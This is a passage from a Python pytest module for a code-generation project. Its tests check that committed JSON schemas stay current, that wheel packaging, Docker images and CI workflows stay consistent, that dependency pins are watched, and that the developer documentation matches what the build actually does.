            page,
        )
        assert block is not None, "the page no longer shows the example after that sentence"
        shown = [line[3:] for line in block.group(1).rstrip("\n").splitlines()]
        assert shown == expected


class Undocumented(StrEnum):
    """A set of values whose members say nothing about themselves.

    Defined here rather than found in the sources, because every enum the product publishes is
    documented - which is exactly what makes the path taken when one is not hard to reach.
    """

    RED = "red"
    GREEN = "green"


class PartlyDocumented(StrEnum):
    """One member with a docstring under it and one without."""

    KNOWN = "known"
    """What this one is for."""

    UNKNOWN = "unknown"


class Tagged(BaseModel):
    """A model over both, to see what a generator makes of them."""

    shade: Undocumented
    tag: Literal[Undocumented.RED] = Undocumented.RED


class TestCarryingTheDocumentationAcross:
    """The machinery behind :class:`PublishedSchema`, at the edges the contracts do not reach."""

    @pytest.mark.parametrize(
        ("written", "shown"),
        [
            (":class:`Limits`", "``Limits``"),
            (":data:`~ddd.models.common.Identifier`", "``Identifier``"),
            (":doc:`the project file <project>`", "``the project file``"),
            (":doc:`<project>`", "``project``"),
            ("nothing to do here", "nothing to do here"),
        ],
    )
    def test_a_role_becomes_the_text_sphinx_would_have_shown(
        self, written: str, shown: str
    ) -> None:
        from ddd.models.schema import as_markdown

        assert as_markdown(written) == shown

    def test_the_marker_of_an_rst_literal_block_does_not_reach_the_reader(self) -> None:
        """In markdown the indent alone makes the block, so the ``::`` is just two characters."""
        from ddd.models.schema import as_markdown

        assert as_markdown("accepts this form::\n\n    {}\n") == "accepts this form:\n\n    {}\n"

    def test_a_member_with_no_docstring_is_left_out(self) -> None:
        from ddd.models.schema import value_documentation

        assert value_documentation(PartlyDocumented) == {"known": "What this one is for."}

    def test_annotated_assignments_are_read_as_well_as_plain_ones(self) -> None:
        """Enum members are assigned, model fields are annotated; both carry a docstring."""
        from ddd.models import Project
        from ddd.models.schema import member_docstrings

        assert "also the a2l project and module name" in member_docstrings(Project)["name"]

    def test_a_class_with_no_readable_source_documents_nothing(self) -> None:
        """A schema published without the per-value docs beats a schema not published at all."""
        from ddd.models.schema import member_docstrings

        assert member_docstrings(type("Built", (), {})) == {}

    def test_something_that_is_not_a_class_documents_nothing(self) -> None:
        from ddd.models.schema import member_docstrings

        assert member_docstrings(commands) == {}  # type: ignore[arg-type]

    def test_an_undocumented_set_of_values_is_published_as_pydantic_wrote_it(self) -> None:
        """No half measure: silence is better than a dropdown that explains only some entries."""
        from ddd.models.schema import PublishedSchema

        schema = Tagged.model_json_schema(schema_generator=PublishedSchema)
        assert schema["$defs"]["Undocumented"]["enum"] == ["red", "green"]
        assert "enumDescriptions" not in schema["$defs"]["Undocumented"]
        assert "description" not in schema["properties"]["tag"]


class TestCommittedSchemas:
    """The schemas in ``schemas/`` are generated, committed and pointed at by the examples.

    Committing a derived artefact is a deliberate exception to how the rest of this
    repository works, and it is made for one reason: an editor cannot bind a description
    file to a schema that is not there, so cloning the project or unpacking the sdist has to
    be enough to get completion and validation on the examples. The price of the exception is
    that it can go stale, which is what these tests are for.
    """

    def test_every_committed_schema_is_current(self) -> None:
        from ddd.cli import SCHEMA_FILENAME, schema_models, schema_text

        for kind in sorted(schema_models()):
            path = ROOT / "schemas" / SCHEMA_FILENAME.format(kind=kind)
            assert path.is_file(), f"{path.name} is missing; run: ddd schema all -o schemas"
            assert path.read_text(encoding="utf-8") == schema_text(kind), (
                f"{path.name} is out of date with the models. Regenerate it with "
                f"'ddd schema all -o schemas' and commit the result."
            )

    def test_every_example_points_at_a_schema_that_exists(self) -> None:
        """A dangling ``$schema`` is worse than none: the editor reports it on every open."""
        bound = 0
        for path in sorted((ROOT / "examples").rglob("*.ddd.json")):
            document = json.loads(path.read_text(encoding="utf-8"))
            reference = document.get("$schema")
            assert reference is not None, f"{path.name} carries no $schema binding"
            target = (path.parent / reference).resolve()
            assert target.is_file(), f"{path.name} points at {reference}, which does not exist"
            # and it points at the schema of the kind it actually is
            kind = next(
                key
                for key in (
                    "project",
                    "component",
                    "types",
                    "units",
                    "sections",
                    "constants",
                    "rasters",
                )
                if key in document
            )
            assert target.name == f"ddd_{kind}.schema.json", (
                f"{path.name} is a {kind} file but points at {target.name}"
            )
            bound += 1
        assert bound, "no examples were checked; has the layout changed?"

    def test_the_examples_validate_against_their_own_schemas(self) -> None:
        """What an editor does with the binding, done here so it cannot silently break.

        jsonschema is a development dependency rather than something this skips without, which
        is the whole point: skipping is how a check that guards an integration stops running
        without anybody deciding that it should.
        """
        for path in sorted((ROOT / "examples").rglob("*.ddd.json")):
            document = json.loads(path.read_text(encoding="utf-8"))
            schema = json.loads((path.parent / document["$schema"]).read_text(encoding="utf-8"))
            jsonschema.validate(document, schema)


class TestPackagedResources:
    """Paths into the installed package, which a source checkout can hide being wrong.

    ``ddd templates-dir`` and ``ddd cmake-dir`` look for files that are force-included into
    the wheel. Both fall back to the repository layout, so a miscounted ``parents[n]`` still
    works in a checkout and fails only once somebody installs the wheel - which is to say,
    only for a customer.
    """

    def test_the_package_root_is_the_ddd_package(self) -> None:
        import ddd
        from ddd.backends.c.backend import package_root

        assert package_root() == Path(ddd.__file__).resolve().parent

    def test_the_wheel_ships_what_those_commands_look_for(self) -> None:
        """Each force-included destination has to be where the lookup expects to find it."""
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        destinations = set(
            metadata["tool"]["hatch"]["build"]["targets"]["wheel"]["force-include"].values()
        )
        assert "ddd/templates" in destinations, "ddd templates-dir would find nothing installed"
        assert "ddd/cmake/Ddd.cmake" in destinations, "ddd cmake-dir would find nothing installed"

    def test_the_archives_carry_the_compiled_gui_pages(self) -> None:
        """git ignores the pages npm compiles, and only an artifact pattern puts a file git
        ignores into an archive - without it the wheel installs a ddd gui with nothing to serve."""
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        targets = metadata["tool"]["hatch"]["build"]["targets"]
        assert "/src/ddd/gui/static" in targets["wheel"]["artifacts"]
        assert "/src/ddd/gui/static" in targets["sdist"]["artifacts"]
        assert "/gui" in targets["sdist"]["include"]

    @pytest.mark.parametrize(
        ("source", "start"),
        [
            (".github/workflows/publish.yml", "\n  build:\n"),
            ("docker/Dockerfile", " AS pages\n"),
            (".github/workflows/ci.yml", "\n  dev-build:\n"),
        ],
        ids=["the release build", "the image", "the development build"],
    )
    def test_every_build_that_packages_the_pages_type_checks_them(
        self, source: str, start: str
    ) -> None:
        """``npm run build`` is ``vite build``, which strips the types without checking them, so
        a file format the pages have not caught up with fails a build only where the type check
        runs. A release can be cut from a commit ci never saw, and an image built from a tree
        it never saw; without the check the types generated before the build are generated for
        nothing."""
        section = (ROOT / source).read_text(encoding="utf-8").split(start, 1)[1]
        command = next(
            line
            for line in section.splitlines()
            if "npm run build" in line and not line.lstrip().startswith("#")
        )
        assert "npm run schemas && npm run typecheck && npm run build" in command, command.strip()

    def test_the_developer_page_names_the_licences_the_pages_may_bundle(self) -> None:
        """Exactly the ones the build accepts: "BSD" named a family whose members other than
        the two listed the build turns away."""
        script = (ROOT / "gui" / "scripts" / "licenses.mjs").read_text(encoding="utf-8")
        listed = re.search(r"const ALLOWED = new Set\(\[(.*?)\]\)", script)
        assert listed is not None, "gui/scripts/licenses.mjs no longer lists what it accepts"
        named = re.search(
            r"refuses a bundled package whose licence is not (.+?)\.(?:\s|$)",
            flattened(PAGES["docs/developer_documentation.rst"]),
        )
        assert named is not None, "the developer page no longer says which licences are accepted"
        assert re.split(r", | or ", named.group(1)) == re.findall(r'"([^"]+)"', listed.group(1))

    def test_the_developer_page_says_what_the_licence_walk_lists_and_refuses(self) -> None:
        """20:M11. The page called the canvas's two packages MIT like every other bundled one,
        where the lock file's production packages are Apache-2.0, ISC, BSD-3-Clause and 0BSD as
        well, and it said nothing of what the walk lists: since 20:I2, every installed production
        package of the lock file, the build refusing one it missed. Held to the script, for what
        the page says it reads and refuses, and to the lock file, for the two licences."""
        said = flattened(PAGES["docs/developer_documentation.rst"])
        claims = {
            "what it writes": "The build writes the licence of every package the pages bundle "
            "into ``third-party-licenses.txt``, beside them",
            "what it lists": "It lists every production package of ``gui/package-lock.json`` "
            "that is installed",
            "how": "it walks npm's own tree of them, reads each one's directory off the lock "
            "file rather than off a path npm prints",
            "what it refuses": "refuses, naming each, a production package of the lock file the "
            "walk did not list - which would ship without its notice, and past the licence check "
            "- and a package it listed that the lock file does not hold",
            "the canvas": "laid out with ``@dagrejs/dagre``, both MIT.",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the developer page no longer says {missing}"
        assert "like every other bundled package" not in said
        script = (ROOT / "gui" / "scripts" / "licenses.mjs").read_text(encoding="utf-8")
        for read in (
            "npm ls --omit=dev --all --long --json",
            'readFileSync(join(root, "package-lock.json")',
            "const directory = join(root, key);",
            "not listed, a production package of the lock file",
            "not in the lock file",
            "third-party-licenses.txt",
        ):
            assert read in script, f"gui/scripts/licenses.mjs no longer has {read!r}"
        lock = json.loads((ROOT / "gui" / "package-lock.json").read_text(encoding="utf-8"))
        licences = {
            key.rpartition("node_modules/")[2]: entry.get("license")
            for key, entry in lock["packages"].items()
            if key and not entry.get("dev")
        }
        assert licences["@xyflow/react"] == licences["@dagrejs/dagre"] == "MIT"


class TestTheCompileService:
    """The container that compiles what the c backend generates, and the page's account of it.

    ci builds the image and runs one service in it; it does not run *this* one, which
    compiles and links what the generator wrote, so what holds the script and the page
    together is what can be read here: the numbers the generated artefacts page shows under
    ``== symbols``, which went two objects stale when the demo gained its two strings, and the
    path the verification reads, which has to be the file the generation writes.
    """

    def block(self) -> str:
        """The ``== symbols`` transcript of the generated artefacts page, both variants."""
        return (
            PAGES["docs/generated_artefacts.rst"]
            .split("== symbols   [base]", 1)[1]
            .split("\n\n", 1)[0]
        )

    def test_the_page_counts_the_variables_the_demo_declares(
        self, capsys: pytest.CaptureFixture[str]
    ) -> None:
        """Counted by the script the container runs, over a fresh dump of the shipped demo.

        It is not a ``$ ddd`` command, so the transcript harness never reaches it; the demo
        gained ``SoftwareLabel`` and ``StateName`` with the strings and the block went on
        saying twenty-one.
        """
        assert main(["dump", str(DEMO), "--format", "json"]) == EXIT_OK
        declarations = verify_symbols.defines(json.loads(capsys.readouterr().out))
        declared = {entry["name"] for entry in declarations}
        conditional = {entry["name"] for entry in declarations if entry["condition"]}
        shown = self.block()
        assert f"{len(declared) - len(conditional)} of {len(declared)} declared" in shown, (
            f"the [base] run defines every one of the {len(declared)} variables the demo "
            f"declares but the {len(conditional)} behind a condition"
        )
        assert f"{len(declared)} of {len(declared)} declared" in shown, (
            f"the [defines] run defines all {len(declared)} of them"
        )
        for name in sorted(conditional):
            assert f"conditional, absent : {name}" in shown
            assert f"conditional, present: {name}" in shown

    def test_the_dictionary_verified_is_the_one_the_generation_wrote(self) -> None:
        """One analysis, not two. The second was a ``ddd dump`` that had to be handed the
        severity overrides of the first by hand, and exited 1 on the findings the first had
        been told to tolerate."""
        script = (ROOT / "docker" / "compile.sh").read_text(encoding="utf-8")
        written = re.search(r'--dictionary "([^"]+)"', script)
        read = re.search(r'verify_symbols\.py "([^"]+)"', script)
        assert written is not None, "the generation does not write the dictionary it verifies"
        assert read is not None, "nothing hands the dictionary to the symbol check"
        assert written.group(1) == read.group(1)

    def test_the_image_ships_the_diagram_program_the_docs_build_uses(self) -> None:
        """``docs/conf.py`` names the launcher on the PATH, which is what the image installs.

        It used to say the image ships a jar at ``/plantuml.jar``; it never did, so the
        default path never existed and the fallback was always what ran.
        """
        dockerfile = (ROOT / "docker" / "Dockerfile").read_text(encoding="utf-8")
        assert "plantuml" in dockerfile, "the image no longer installs plantuml at all"
        assert ".jar" not in dockerfile, (
            "the image ships a jar again, and docs/conf.py says the launcher on the PATH is "
            "what the documentation build runs"
        )


class TestTheDevelopmentImage:
    """What the image installs, and what builds it.

    The compose services are the local equivalents of the ci jobs, and the image they share
    was the one thing no job ever built - which is how a ``COPY`` of a directory removed
    three releases earlier went on failing ``docker compose build`` until somebody tried to
    run a service.
    """

    def compose(self) -> str:
        return (ROOT / "docker-compose.yml").read_text(encoding="utf-8")

    def test_the_documentation_service_runs_out_of_the_image(self) -> None:
        """A service installing its own requirements is a second, unpinned build step.

        ``docs`` reinstalled ``.[docs]`` on every run - a network round trip before every
        documentation build, and a set of versions that has nothing to do with the image the
        other five services share.  The image carries them now.
        """
        docs = self.compose().split("docs:", 1)[1]
        assert "pip install" not in docs.split("shell:", 1)[0], (
            "the docs service installs its requirements again on every run"
        )
        dockerfile = (ROOT / "docker" / "Dockerfile").read_text(encoding="utf-8")
        assert re.search(r'pip install[^\n]*"\.\[[^"]*docs[^"]*\]"', dockerfile), (
            "the image does not install the documentation requirements, so the docs service "
            "has nothing to build with"
        )

    def test_a_workflow_builds_it(self) -> None:
        """Otherwise the first person to need the image is the one who finds it broken."""
        built = [
            workflow.name
            for workflow in sorted((ROOT / ".github" / "workflows").glob("*.yml"))
            if "docker compose build" in workflow.read_text(encoding="utf-8")
        ]
        assert built, (
            "no workflow builds docker/Dockerfile, so nothing notices when the image stops "
            "building until somebody runs a service"
        )


def test_the_screenshot_image_is_the_playwright_the_page_pins() -> None:
    """The reference images are only true of one renderer: the Playwright the page pins, in its
    own Linux image. A bump of one without the other photographs with a browser the references
    were not made with, and every story fails at once for no reason of its own."""
    pinned = json.loads((ROOT / "gui" / "package.json").read_text(encoding="utf-8"))[
        "devDependencies"
    ]["@playwright/test"]
    image = f"mcr.microsoft.com/playwright:v{pinned}-noble"
    assert image in (ROOT / "docker-compose.yml").read_text(encoding="utf-8")
    assert image in (ROOT / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")


def workflow_actions() -> dict[str, set[str]]:
    """Every action the workflows use, to the set of refs they pin it at."""
    used: dict[str, set[str]] = {}
    for workflow in sorted((ROOT / ".github" / "workflows").glob("*.yml")):
        text = workflow.read_text(encoding="utf-8")
        for action, ref in re.findall(r"uses:\s*([\w.-]+/[\w.-]+)@(\S+)", text):
            used.setdefault(action, set()).add(ref)
    return used


def dependabot() -> dict[str, list[str]]:
    """Each ecosystem dependabot watches, to the directories it watches it in.

    Read with a regex rather than a yaml parser, as the pre-commit hook definition is: the
    file is a handful of ``key: value`` lines, and a yaml dependency in the test requirements
    would be a larger commitment than the thing being read.
    """
    text = (ROOT / ".github" / "dependabot.yml").read_text(encoding="utf-8")
    entries = re.findall(
        r"package-ecosystem:\s*\"?([\w-]+)\"?.*?directory:\s*\"?([^\s\"]+)", text, flags=re.S
    )
    assert len(entries) == text.count("package-ecosystem:"), (
        "an entry of dependabot.yml names no directory"
    )
    watched: dict[str, list[str]] = {}
    for ecosystem, directory in entries:
        watched.setdefault(ecosystem, []).append(directory)
    return watched


class TestWhatKeepsTheToolchainMoving:
    """Everything this repository pins, and the one thing that proposes moving it.

    Nothing here moves on its own - the actions are pinned by major tag, the two tools that
    are gates are capped to a minor, the extension's and the browser interface's lock files
    pin exactly - which is what makes a build reproducible and, without something proposing
    the updates, what makes a release the moment somebody discovers the toolchain has moved
    on without them.
    """

    @pytest.mark.parametrize("ecosystem", ["github-actions", "pip", "npm"])
    def test_every_manifest_of_this_repository_is_watched(self, ecosystem: str) -> None:
        watched = dependabot()
        assert ecosystem in watched, (
            f"nothing proposes an update for {ecosystem}, so those pins move only when a "
            f"release is already blocked by one of them"
        )
        for directory in watched[ecosystem]:
            assert (ROOT / directory.lstrip("/")).resolve().is_dir(), (
                f"{ecosystem} is watched in {directory}, which is not a directory"
            )

    def test_the_node_manifests_are_watched_where_they_live(self) -> None:
        """A directory that does not hold the manifest is watched in silence: dependabot
        reports "no dependencies found" on its own page and nothing else."""
        watched = {Path(directory.lstrip("/")) for directory in dependabot()["npm"]}
        assert watched == {Path("editors/vscode"), Path("gui")}
        for directory in watched:
            assert (ROOT / directory / "package.json").is_file()
            assert (ROOT / directory / "package-lock.json").is_file()

    @pytest.mark.parametrize("tool", ["ruff", "mypy"])
    def test_the_two_tools_that_are_gates_are_capped(self, tool: str) -> None:
        """A library's new release breaks a test; these two fail the lint job by design.

        ``ruff format --check`` disagrees with whatever the new release decided to reformat,
        and a ``mypy`` minor adds inferences that strict mode reports - on whatever ran next,
        which on the wrong day is the release. Everything else here is a lower bound.
        """
        requirements = (ROOT / "requirements-dev.txt").read_text(encoding="utf-8")
        line = next(
            line for line in requirements.splitlines() if line.strip().startswith(f"{tool}>")
        )
        assert "<" in line, (
            f"{line.strip()} takes whatever {tool} is released next, which turns the lint job "
            f"red on the day it is released rather than on the day somebody upgrades it"
        )

    def test_the_documentation_is_built_with_one_sphinx(self) -> None:
        """20:M13. The documentation is built with ``-W``, so a sphinx release that warns about
        anything the pages do fails the build, as the two gates above fail the lint job. A lower
        bound took whichever sphinx was newest on the day, and on the wrong day that is a
        release's documentation. Exact, the pin is moved by a pull request dependabot opens,
        which builds the documentation with the new one before it is merged."""
        requirements = (ROOT / "requirements-docs.txt").read_text(encoding="utf-8")
        line = next(
            line.strip()
            for line in requirements.splitlines()
            if re.match(r"sphinx\s*[<>=!~]", line.strip(), re.IGNORECASE)
        )
        assert re.fullmatch(r"sphinx==\d+(?:\.\d+)+", line), (
            f"{line} takes whichever sphinx is newest on the day the documentation is built"
        )
        assert "/" in dependabot()["pip"], "nothing proposes moving the pin"

    def test_publish_installs_the_release_s_tools_at_one_version(self) -> None:
        """20:M13. Publish installed whichever pip, build and twine were newest on the morning of
        a release, after the suite had passed: a build or a twine that changed what it writes or
        accepts changed the release, or failed it. They come from ``requirements-release.txt``,
        every line of which is one version, and which dependabot reads, as it reads every
        requirements file at the root."""
        requirements = (ROOT / "requirements-release.txt").read_text(encoding="utf-8")
        pinned = [
            line.strip()
            for line in requirements.splitlines()
            if line.strip() and not line.lstrip().startswith("#")
        ]
        assert sorted(line.split("==", 1)[0] for line in pinned) == ["build", "twine"]
        assert all(re.fullmatch(r"[\w-]+==\d+(?:\.\d+)+", line) for line in pinned), pinned
        build = uncommented(job(PUBLISH_WORKFLOW, "build"))
        assert "python -m pip install -r requirements-release.txt" in build
        installs = re.findall(r"pip install[^\n]*", build)
        # By the words of each line: an option's dashes are no word, so a pattern looking for
        # --upgrade between word boundaries never finds it.
        loose = [
            found
            for found in installs
            if {"build", "twine", "--upgrade", "-U"} & set(found.split())
        ]
        assert not loose, f"the release installs a tool at whatever version is newest: {loose}"
        assert "/" in dependabot()["pip"], "nothing proposes moving the pins"

    def test_the_build_backend_is_one_version(self) -> None:
        """20:M13. ``pyproject.toml`` required hatchling and hatch-requirements-txt at whatever
        was newest, so a release of the backend changed the wheel every build of the project
        wrote - the release's among them - on the day it came out."""
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        requires = metadata["build-system"]["requires"]
        assert sorted(line.split("==", 1)[0] for line in requires) == [
            "hatch-requirements-txt",
            "hatchling",
        ]
        assert all(re.fullmatch(r"[\w-]+==\d+(?:\.\d+)+", line) for line in requires), requires

    def test_the_extension_is_packaged_by_one_vsce(self) -> None:
        """20:M13. The extension's scripts ran ``npx --yes @vscode/vsce``, whichever vsce was
        newest: on the day a release of it changed what it packages or refuses, so did the
        ``.vsix`` the release attaches. Every script naming it names one version."""
        manifest = json.loads(
            (ROOT / "editors" / "vscode" / "package.json").read_text(encoding="utf-8")
        )
        named = [
            found
            for command in manifest["scripts"].values()
            for found in re.findall(r"@vscode/vsce(\S*)", command)
        ]
        assert named, "no script of the extension runs vsce"
        assert len(set(named)) == 1, f"the scripts run vsce at {sorted(set(named))}"
        assert re.fullmatch(r"@\d+(?:\.\d+)+", named[0]), f"vsce is run as @vscode/vsce{named[0]}"

    def test_the_page_says_the_documentation_s_sphinx_is_one_release(self) -> None:
        """Where the maintainer reads what is pinned, and what a pin is held to."""
        said = flattened(PAGES["docs/developer_documentation.rst"])
        claims = {
            "the pin": "``sphinx`` is pinned to one release in ``requirements-docs.txt``",
            "why": "the documentation is built with ``-W``, so a sphinx that warns about "
            "anything new fails the documentation's build",
            "what holds it": "both caps to being caps, and sphinx",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the developer page no longer says {missing}"

    def test_the_page_says_where_the_release_s_tools_are_pinned(self) -> None:
        """Each pin's home, and the two dependabot may not move."""
        said = flattened(PAGES["docs/developer_documentation.rst"])
        claims = {
            "build and twine": "``build`` and ``twine`` in ``requirements-release.txt``, which "
            "``publish.yml`` installs them from",
            "the backend": "``hatchling`` and ``hatch-requirements-txt`` in the "
            "``[build-system]`` table of ``pyproject.toml``",
            "vsce": "``@vscode/vsce`` in the scripts of ``editors/vscode/package.json``",
            "what dependabot may not reach": "Dependabot may not reach the backend, since its "
            "documentation says nothing of ``[build-system]``",
            "what holds them": "the release's tools each to one version",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the developer page no longer says {missing}"

    def test_the_three_say_alike_what_dependabot_may_not_reach(self) -> None:
        """``dependabot.yml`` said its pip entry does not reach the backend ``pyproject.toml``
        pins in ``[build-system]``, where the page and ``pyproject.toml`` said it may not.
        Dependabot's documentation says nothing of that table, so the three now say what holds:
        perhaps, which its first weekly run shows; and of vsce, inside an ``npx`` command, that
        no entry reaches it."""
        config = comments_of((ROOT / ".github" / "dependabot.yml").read_text(encoding="utf-8"))
        manifest = comments_of((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        page = flattened(PAGES["docs/developer_documentation.rst"])
        claims = {
            "dependabot.yml, the backend": (
                config,
                "Perhaps the backend that pyproject.toml pins in [build-system] as well: "
                "Dependabot's documentation says nothing of that table, so its first weekly run "
                "shows whether it proposes a move there.",
            ),
            "dependabot.yml, vsce": (
                config,
                "Not the vsce the extension's scripts name: a version inside an npx command is no "
                "dependency.",
            ),
            "pyproject.toml": (
                manifest,
                "Dependabot's documentation says nothing of this table, so a move here may have "
                "to be made by hand.",
            ),
            "the page, the backend": (
                page,
                "Dependabot may not reach the backend, since its documentation says nothing of "
                "``[build-system]`` - its first weekly run shows whether it does -",
            ),
            "the page, vsce": (
                page,
                "and cannot reach vsce, since a version written into an ``npx`` command is no "
                "dependency it reads: vsce is moved by hand, and the backend may have to be.",
            ),
        }
        missing = [what for what, (text, claim) in claims.items() if claim not in text]
        assert not missing, f"no longer said: {missing}"
        assert "Not the backend" not in config

    def test_an_action_is_pinned_at_one_version_across_the_workflows(self) -> None:
        """Three workflows, one toolchain: a version bumped in two of them and not the third
        is how ci ran an upload two majors behind the one the release used."""
        disagreeing = {
            action: sorted(refs) for action, refs in workflow_actions().items() if len(refs) > 1
        }
        assert not disagreeing, (
            f"the workflows pin the same action at different versions: {disagreeing}"
        )


class TestContinuousIntegration:
    """The classifiers are a public claim about what this package runs on."""

    def test_every_advertised_python_version_is_tested(self) -> None:
        """A version advertised on the index but absent from the matrix is untested support.

        Adding a classifier costs one line and nothing checks it, so the claim and the
        evidence drift apart silently - in the direction of claiming more.
        """
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        advertised = {
            classifier.rsplit("::", 1)[1].strip()
            for classifier in metadata["project"]["classifiers"]
            if classifier.startswith("Programming Language :: Python ::")
        }
        workflow = (ROOT / ".github" / "workflows" / "ci.yml").read_text(encoding="utf-8")
        listed = re.search(r"python-version: \[([^]]*)\]", workflow)
        assert listed is not None, "the ci matrix no longer lists the python versions"
        tested = set(re.findall(r"\d+\.\d+", listed.group(1)))
        assert tested == advertised, (
            f"ci tests python {sorted(tested)} but the package advertises {sorted(advertised)}"
        )

    def test_every_advertised_system_is_tested(self) -> None:
        """20:M12, decision 20.6. The package claimed to run on any system, and ci runs ubuntu
        and windows alone: no cell runs macOS. Its classifiers name the two systems the matrix
        runs, and a system added to either without the other fails here."""
        metadata = tomllib.loads((ROOT / "pyproject.toml").read_text(encoding="utf-8"))
        advertised = {
            classifier
            for classifier in metadata["project"]["classifiers"]
            if classifier.startswith("Operating System ::")
        }
        listed = re.search(r"^        os: \[([^]]*)\]$", CI_WORKFLOW, re.M)
        assert listed is not None, "the ci matrix no longer lists the systems"
        systems = {
            "ubuntu-latest": "Operating System :: POSIX :: Linux",
            "windows-latest": "Operating System :: Microsoft :: Windows",
        }
        tested = {
            systems.get(runner, f"a system for {runner}")
            for runner in re.findall(r"[\w.-]+", listed.group(1))
        }
        assert tested == advertised, (
            f"ci tests {sorted(tested)} but the package advertises {sorted(advertised)}"
        )

    def test_the_workflow_and_the_page_say_which_systems_are_claimed(self) -> None:
        said = comments_of(CI_WORKFLOW)
        page = flattened(PAGES["docs/developer_documentation.rst"])
        claims = {
            "the workflow": "The package claims python 3.12, 3.13 and 3.14, on Windows and "
            "Linux, which its classifiers list.",
            "the workflow, macOS": "No cell runs macOS, and the package does not claim it.",
            "the page": "the six combinations the classifiers in ``pyproject.toml`` advertise: "
            "Windows and Linux, and not macOS, which no cell runs",
            "the page, the test": "so advertising a new interpreter or a new system without "
            "testing it fails",
        }
        missing = [
            what
            for what, claim in claims.items()
            if claim not in (said if what.startswith("the workflow") else page)
        ]
        assert not missing, f"no longer said: {missing}"
        assert "os independent" not in said


class TestWhatThePageSaysOfCi:
    """20:M11. The developer page's account of ``ci.yml`` counted two jobs and five more where
    the workflow has eight, never described ``gui-screenshots``, and left it out of the jobs
    ``dev-build`` waits for; and it gave the suite a couple of minutes where it takes about
    seven. Each count and list is held here to the workflow it describes."""

    @staticmethod
    def section() -> str:
        """The page's section on continuous integration, its line breaks flattened."""
        page = PAGES["docs/developer_documentation.rst"]
        section = page.split("\nContinuous integration\n", 1)[1]
        return flattened(section.split("\n.. _development-builds:", 1)[0])

    def test_it_counts_every_job_of_ci_and_names_each(self) -> None:
        said = self.section()
        counted = re.search(r"in (\w+) jobs, ``test`` and ``lint``, and (\w+) more", said)
        assert counted is not None, "the page no longer counts the jobs of ci.yml"
        names = job_names(CI_WORKFLOW)
        total = NUMBER_WORDS[counted.group(1)] + NUMBER_WORDS[counted.group(2)]
        assert total == len(names), f"the page counts {total} jobs, and ci.yml has {names}"
        unnamed = [name for name in names if f"``{name}``" not in said]
        assert not unnamed, f"the page's section on ci never names {unnamed}"

    def test_it_says_what_gui_screenshots_does(self) -> None:
        said = self.section()
        claims = {
            "what it does": "``gui-screenshots`` photographs every story of ``gui/`` and "
            "compares each with its reference image, committed in ``gui/screenshots/references`` "
            "beside the spec that photographs them",
            "where": "in Playwright's own Linux image, of the version ``gui/package.json`` pins, "
            "which is the one place those images are made",
            "what it catches": "a look that changes by accident fails here, and one changed on "
            "purpose arrives with its new references in the same pull request",
            "what a failure leaves": "A run of it that fails uploads the differences as "
            "``screenshots-diff``.",
        }
        missing = [what for what, claim in claims.items() if claim not in said]
        assert not missing, f"the developer page no longer says {missing}"
        assert "name: screenshots-diff" in job(CI_WORKFLOW, "gui-screenshots")
        # Where the references are: the screenshot run's own directory, the spec's, as its
        # configuration places them, and not beside the stories in src/.
        config = (ROOT / "gui" / "playwright.screenshots.config.ts").read_text(encoding="utf-8")
        assert 'testDir: "screenshots"' in config
        assert 'snapshotPathTemplate: "{testDir}/references/{arg}{ext}"' in config
        assert (ROOT / "gui" / "screenshots" / "stories.spec.ts").is_file()
        assert sorted((ROOT / "gui" / "screenshots" / "references").glob("*.png"))
        commented = comments_of(job(CI_WORKFLOW, "gui-screenshots"))
        assert (
            "compared with its reference image, committed in gui/screenshots/references beside "
            "the spec that photographs them"
        ) in commented
        assert "beside the stories" not in commented + said

    def test_it_lists_every_job_dev_build_waits_for(self) -> None:
        """The development builds' section names what ``dev-build`` waits for, which its
        ``needs`` states: a job added to ``ci.yml`` joins both, or this fails."""
        said = flattened(PAGES["docs/developer_documentation.rst"])
        listed = re.search(r"``dev-build`` waits for every other job of the run - (.+?) - so", said)
        assert listed is not None, "the page no longer lists what dev-build waits for"
        named = re.findall(r"``([\w-]+)``", listed.group(1))
        waited = re.search(r"^    needs: \[([^]\n]*)\]$", job(CI_WORKFLOW, "dev-build"), re.M)
        assert waited is not None, "dev-build no longer lists the jobs it waits for"
        assert named == waited.group(1).split(", ")
        assert (
            "a test holds a job added to ``ci.yml`` to joining the list, and another holds this "
            "one to it"
        ) in said

    def test_it_gives_the_suite_the_minutes_it_was_timed_at(self) -> None:
        """Timed on a fresh checkout of the branch that wrote it, at c5adc2e0: 9670 tests in
        6 m 55 s, and 6 m 35 s for the gates of the two commits after it, in the warm checkout. A
        couple of minutes was neither."""
        said = flattened(PAGES["docs/developer_documentation.rst"])
        assert (
            "The whole suite takes minutes rather than seconds, how many varying with the "
            "machine - about seven, in a fresh checkout, on the Linux machine it was last timed "
            "on -"
        ) in said
        assert "a couple of minutes" not in said


SKIPPING = {"skip", "skipif", "importorskip", "xfail"}
"""The four ways pytest is asked to report a test as something other than run or failed."""


def pytest_attributes(source: str) -> set[str]:
    """Every ``pytest.…`` name an expression in the module reaches for.

    Read as syntax rather than as text, so that a test *about* skipping - this one - can name
    the calls it forbids without matching itself.
    """
    found = set()
    for node in ast.walk(ast.parse(source)):
        if isinstance(node, ast.Attribute):
            parts = []
            root: ast.expr = node
            while isinstance(root, ast.Attribute):
                parts.append(root.attr)
                root = root.value
            if isinstance(root, ast.Name) and root.id == "pytest":
                found.add(".".join(["pytest", *reversed(parts)]))
    return found


class TestTheSuiteRunsEverythingEverywhere:
    """The convention the developer page states, and the controls under the guards.

    Two failure modes that both look like a green run. A test that skips reports success
    without having run, so the behaviour it covers is covered on somebody's machine and
    nowhere else; and a guard whose regex or walker finds nothing passes over an empty list,
    which is how the count of the checks with a fixed severity went stale - the sentence it
    counts was reworded, the guard stopped recognising it, and nothing was red.
    """

    @pytest.mark.parametrize("module", sorted(path.name for path in (ROOT / "tests").glob("*.py")))
    def test_nothing_in_the_suite_skips(self, module: str) -> None:
        """``docs/developer_documentation.rst`` states this as a rule; here it is enforced.

